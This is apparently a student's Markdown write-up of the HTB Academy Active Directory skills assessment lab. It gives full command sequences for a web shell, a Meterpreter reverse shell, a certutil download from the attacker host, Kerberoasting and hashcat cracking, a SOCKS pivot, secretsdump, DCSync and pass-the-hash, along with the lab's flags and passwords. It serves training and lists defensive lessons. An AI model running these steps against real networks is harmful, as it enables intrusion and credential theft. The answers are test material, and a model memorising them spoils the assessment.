---
tags:
  - cpts
  - active-directory
  - skills-assessment
  - kerberoasting
  - pivoting
  - dcsync
  - lateral-movement
date: "2026-08-14"
status: complete
difficulty: expert
---

# 🎯 AD Enumeration & Attacks - Skills Assessment Part I

> [!ABSTRACT] Overview
> **Skills Assessment Part I** provides a comprehensive practical evaluation of Active Directory enumeration and attack techniques learned throughout the HTB Academy module. This assessment covers the complete attack chain from initial web access to full domain compromise, incorporating pivoting, credential dumping, Kerberoasting, ACL abuse, and DCSync attacks.
> 
> **🎯 Assessment Scope:** 8 progressive questions demonstrating real-world AD penetration testing methodology.

---

## 🌐 Question 1: Initial Web Access

> [!SUCCESS] Task: Initial Foothold
> *"Submit the contents of the flag.txt file on the administrator Desktop of the web server"*

> [!EXAMPLE] Solution Steps
> **Step 1: Discover Web Shell**
> ```bash
> # Navigate to discovered upload directory
> http://TARGET_IP/uploads/antak.aspx
> 
> # Credentials: admin:My_W3bsH3ll_P@ssw0rd!
> ```
> 
> **Step 2: Access First Flag**
> ```powershell
> # In Antak web shell:
> cat c:\users\administrator\desktop\flag.txt
> ```

> [!CHECK] Answer
> **`JusT_g3tt1ng_st@rt3d!`**

---

## 🎫 Question 2: Kerberoasting Discovery

> [!SUCCESS] Task: SPN Enumeration
> *"Kerberoast an account with the SPN MSSQLSvc/SQL01.inlanefreight.local:1433 and submit the account name as your answer"*

> [!EXAMPLE] Solution Steps
> **Step 1: Establish Meterpreter Session**
> ```bash
> # Setup web_delivery in msfconsole
> sudo msfconsole -q
> use exploit/multi/script/web_delivery
> set payload windows/x64/meterpreter/reverse_tcp
> set LHOST 10.10.14.13  # Your HTB VPN IP
> set SRVHOST 10.10.14.13
> set TARGET 2
> exploit
> # Copy the generated PowerShell command and execute in Antak web shell
> ```
> 
> **Step 2: Migrate to Stable Process**
> ```bash
> # In meterpreter:
> ps
> migrate 568  # winlogon.exe PID
> getuid       # Verify NT AUTHORITY\SYSTEM
> ```
> 
> **Step 3: Download PowerView & Enumerate SPNs**
> ```bash
> # On attacker machine:
> wget -q https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1
> python3 -m http.server 8000
> ```
> ```powershell
> # In meterpreter shell:
> cd C:\
> certutil.exe -f -urlcache -split http://10.10.14.13:8000/PowerView.ps1 PowerView.ps1
> powershell
> Import-Module .\PowerView.ps1
> Get-DomainUser * -SPN | select samaccountname
> ```

> [!CHECK] Answer
> **`svc_sql`**

---

## 🔑 Question 3: Hash Cracking

> [!SUCCESS] Task: Offline Password Cracking
> *"Crack the account's password. Submit the cleartext value."*

> [!EXAMPLE] Solution Steps
> **Step 1: Extract Kerberos Hash**
> ```powershell
> # In PowerShell session:
> Get-DomainUser -identity svc_sql | get-domainspnticket -format hashcat
> # Extract the hash from output (long $krb5tgs$23$ string)
> ```
> 
> **Step 2: Format Hash for Cracking**
> ```bash
> # Remove whitespace and save to file:
> echo '$krb5tgs$23$*svc_sql$INLANEFREIGHT.LOCAL$MSSQLSvc/SQL01.inlanefreight.local:1433*$[HASH_DATA]' | tr -d "[:space:]" > tgs_file
> ```
> 
> **Step 3: Crack with Hashcat**
> ```bash
> # Crack TGS hash (Mode 13100):
> hashcat -m 13100 tgs_file /usr/share/wordlists/rockyou.txt
> # Result: svc_sql:lucky7
> ```

> [!CHECK] Answer
> **`lucky7`**

---

## 🌐 Question 4: Lateral Movement

> [!SUCCESS] Task: Pivoting to Internal Network
> *"Submit the contents of the flag.txt file on the Administrator desktop on MS01"*

> [!EXAMPLE] Solution Steps
> **Step 1: Setup Pivoting Infrastructure**
> ```bash
> # In meterpreter session:
> run autoroute -s 172.16.6.0/24
> background
> 
> # Setup SOCKS proxy:
> use auxiliary/server/socks_proxy
> set VERSION 4a  # or 5 depending on config
> set SRVPORT 1080
> run -j
> ```
> 
> **Step 2: Configure Proxychains**
> ```bash
> # Edit /etc/proxychains4.conf and add to bottom:
> [ProxyList]
> socks4  127.0.0.1 1080
> ```
> 
> **Step 3: Access MS01 and Retrieve Flag (via Impacket)**
> ```bash
> # Use Impacket (RECOMMENDED - works better with proxychains than CME)
> proxychains impacket-smbexec INLANEFREIGHT/svc_sql:lucky7@172.16.6.50
> 
> # From the resulting shell:
> type C:\users\administrator\desktop\flag.txt
> ```

> [!CHECK] Answer
> **`spn$_r0ast1ng_on_@n_0p3n_f1re`**

---

## 👤 Questions 5 & 6: Credential Discovery & Extraction

> [!SUCCESS] Task 5: Find Cleartext Credentials
> *"Find cleartext credentials for another domain user. Submit the username as your answer."*

> [!SUCCESS] Task 6: Extract Password
> *"Submit this user's cleartext password."*

> [!EXAMPLE] Solution Steps
> **Step 1: Dump LSA Secrets**
> ```bash
> # Use Impacket secretsdump (MORE RELIABLE than CME --lsa over proxychains):
> proxychains impacket-secretsdump INLANEFREIGHT/svc_sql:lucky7@172.16.6.50
> ```
> 
> **Step 2: Identify Cleartext Credentials**
> ```text
> # Look for cleartext credentials in the output:
> INLANEFREIGHT.LOCAL/tpetty:$DCC2$10240#tpetty#685decd67a67f5b6e45a182ed076d801  # ← Hash
> INLANEFREIGHT\tpetty:Sup3rS3cur3D0m@inU2eR  # ← CLEARTEXT!
> ```

> [!CHECK] Answers
> **Username:** `tpetty`
> **Password:** `Sup3rS3cur3D0m@inU2eR`

---

## 🎯 Question 7: Privilege Analysis

> [!SUCCESS] Task: ACL Abuse Identification
> *"What attack can this user perform?"*

> [!EXAMPLE] Solution Steps
> **Step 1: Analyze tpetty Privileges**
> ```powershell
> # In meterpreter PowerShell session:
> Import-Module .\PowerView.ps1
> $sid = Convert-NameToSid tpetty
> Get-ObjectAcl "DC=inlanefreight,DC=local" -ResolveGUIDs | ? { ($_.ObjectAceType -match 'Replication-Get')} | ?{$_.SecurityIdentifier -match $sid} | select AceQualifier, ObjectDN, ActiveDirectoryRights,SecurityIdentifier,ObjectAceType | fl
> ```
> 
> **Step 2: Identify DCSync Rights**
> ```text
> # Output shows:
> AceQualifier          : AccessAllowed
> ObjectDN              : DC=INLANEFREIGHT,DC=LOCAL
> ActiveDirectoryRights : ExtendedRight
> ObjectAceType         : DS-Replication-Get-Changes
> ObjectAceType         : DS-Replication-Get-Changes-All
> ```

> [!CHECK] Answer
> **`DCSync`**

---

## 👑 Question 8: Domain Takeover

> [!SUCCESS] Task: Full Domain Compromise
> *"Take over the domain and submit the contents of the flag.txt file on the Administrator Desktop on DC01"*

> [!EXAMPLE] Solution Steps
> **Step 1: DCSync Attack**
> ```bash
> # ⚠️ CRITICAL: Use inline password format to avoid proxychains interactive prompt timeouts!
> proxychains impacket-secretsdump INLANEFREIGHT/tpetty:Sup3rS3cur3D0m@inU2eR@172.16.6.3 -just-dc-user administrator
> 
> # Output:
> # Administrator:500:aad3b435b51404eeaad3b435b51404ee:27dedb1dab4d8545c6e1c66fba077da0:::
> ```
> 
> **Step 2: Pass-the-Hash Attack**
> ```bash
> # Use extracted hash to access DC01:
> proxychains impacket-wmiexec administrator@172.16.6.3 -hashes aad3b435b51404eeaad3b435b51404ee:27dedb1dab4d8545c6e1c66fba077da0
> 
> # Verify domain controller access:
> hostname  # Should show: DC01
> ```
> 
> **Step 3: Retrieve Final Flag**
> ```cmd
> type c:\users\administrator\desktop\flag.txt
> ```

> [!CHECK] Answer
> **`r3plicat1on_m@st3r!`**

---

## 🛠️ Critical Troubleshooting Notes

> [!CAUTION] CrackMapExec + Proxychains Issues
> **Problem:** CrackMapExec often incorrectly parses credentials or hangs when routed through `proxychains`.
> ```bash
> # Shows this error or hangs:
> [-] INLANEFREIGHT.LOCAL\$krb5tgs$23$*svc_sql$... STATUS_INVALID_PARAMETER
> ```
> 
> **Solution:** Use Impacket tools instead, and **always use inline credentials** to avoid interactive prompts that break proxychains.
> ```bash
> # Instead of: proxychains crackmapexec smb target -u user -p pass
> # Use: proxychains impacket-smbexec DOMAIN/user:pass@target
> ```

> [!CHECK] Proxychains Best Practices
> **✅ Working Format:**
> ```bash
> # Inline credentials (no interactive prompts):
> proxychains impacket-secretsdump DOMAIN/user:pass@target
> 
> # No sudo with proxychains:
> proxychains impacket-wmiexec user@target -hashes LM:NT
> ```
> 
> **❌ Problematic Format:**
> ```bash
> # Interactive password prompts fail over SOCKS:
> proxychains sudo secretsdump.py DOMAIN/user@target
> 
> # CrackMapExec credential parsing issues:
> proxychains crackmapexec smb target -u user -p pass
> ```

> [!INFO] SOCKS Proxy Stability
> **Common Issues & Solutions:**
> - **Proxy stops automatically / Port conflicts:** Use a different port if 1080 is occupied.
>   ```bash
>   use auxiliary/server/socks_proxy
>   set VERSION 4a  # Match proxychains config exactly
>   set SRVPORT 1082
>   run -j
>   ```
> - Update `/etc/proxychains4.conf` accordingly: `socks4 127.0.0.1 1082`

---

## 🔑 Complete Attack Chain Summary

> [!INFO] Assessment Flow
> ```text
> Web Shell Access → Meterpreter Session → Network Pivoting → Kerberoasting → 
>      ↓                    ↓                    ↓               ↓
> Initial Flag        System Privileges    Internal Network   svc_sql Hash
>      ↓                    ↓                    ↓               ↓
> Credential Dumping → Cleartext Discovery → Privilege Analysis → Domain Takeover
>      ↓                    ↓                    ↓               ↓
>    MS01 Flag           tpetty User         DCSync Rights    Final Flag
> ```

> [!CHECK] Key Skills Demonstrated
> - **Web Application Security:** Shell upload and execution (Antak).
> - **Post-Exploitation:** Meterpreter migration and persistence.
> - **Network Pivoting:** SOCKS proxy, `autoroute`, and `proxychains` configuration.
> - **Active Directory Enumeration:** PowerView and native tools.
> - **Kerberoasting:** SPN discovery and TGS extraction.
> - **Credential Extraction:** LSA secrets and autologon passwords.
> - **ACL Analysis:** Extended rights and privilege identification (DCSync).
> - **Pass-the-Hash:** Administrative access with NTLM hashes via Impacket.

> [!TLDR] Defensive Lessons
> - **Web Security:** Proper upload restrictions and validation.
> - **Credential Storage:** Never store cleartext autologon passwords (LSA Secrets).
> - **Service Accounts:** Enforce strong passwords and use Managed Service Accounts (gMSA) to prevent Kerberoasting.
> - **ACL Management:** Regular audit of dangerous privileges (DCSync/Replication rights).
> - **Network Segmentation:** Limit lateral movement capabilities and restrict SMB/WinRM to management subnets.
> - **Monitoring:** Detection of Kerberoasting (Event 4769) and DCSync activities (Event 4662).
> 
> **🎯 Final Thought:** This Skills Assessment demonstrates the complete AD attack methodology - from initial foothold to full domain compromise using practical techniques that work reliably in real-world scenarios!